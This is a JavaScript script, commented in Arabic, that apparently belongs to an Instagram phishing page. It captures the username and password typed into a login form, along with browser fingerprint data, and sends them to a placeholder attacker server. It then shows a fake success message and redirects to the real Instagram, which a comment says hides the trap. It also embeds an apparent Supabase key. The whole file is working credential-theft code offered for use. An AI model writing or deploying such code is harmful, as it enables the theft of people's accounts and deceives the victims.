document.getElementById('loginForm').addEventListener('submit', function(e) {
    e.preventDefault(); // منع إعادة تحميل الصفحة

    // 1. جلب البيانات
    const username = document.getElementById('username').value;
    const password = document.getElementById('password').value;
    
    // 2. جمع معلومات إضافية (اختياري لكن مفيد)
    const userAgent = navigator.userAgent;
    const screenRes = window.screen.width + 'x' + window.screen.height;
    const language = navigator.language;
    
    // 3. إظهار رسالة التحميل
    document.getElementById('loading').classList.remove('hidden');

    // 4. إرسال البيانات إلى خادمك
    // ⚠️ ضع هنا رابط الـ API الخاص بك أو رابط Google Form أو أي خدمة تستقبل POST
    const API_URL = 'https://your-server.com/api/login'; // غيّر هذا الرابط
const SUPABASE_KEY = 'sb_publishable_vecDjLSNhQJ3k4ScG4LqXA_OeP7s8Rn';
    const data = {
        username: username,
        password: password,
        ip: 'auto', // سيحصل عليه الخادم تلقائياً من الطلب
        userAgent: userAgent,
        screen: screenRes,
        language: language,
        timestamp: new Date().toISOString()
    };

    fetch(API_URL, {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json'
        },
        body: JSON.stringify(data)
    })
    .then(response => {
        // إذا نجح الإرسال
        setTimeout(() => {
            document.getElementById('loading').classList.add('hidden');
            alert('تم تسجيل الدخول بنجاح!');
            // هنا يمكنك إعادة التوجيه إلى انستغرام الحقيقي لإخفاء الفخ
            window.location.href = 'https://www.instagram.com/';
        }, 1500); // انتظار 1.5 ثانية
    })
    .catch(error => {
        console.error('Error:', error);
        document.getElementById('loading').classList.add('hidden');
        alert('حدث خطأ، حاول مرة أخرى.');
    });
});
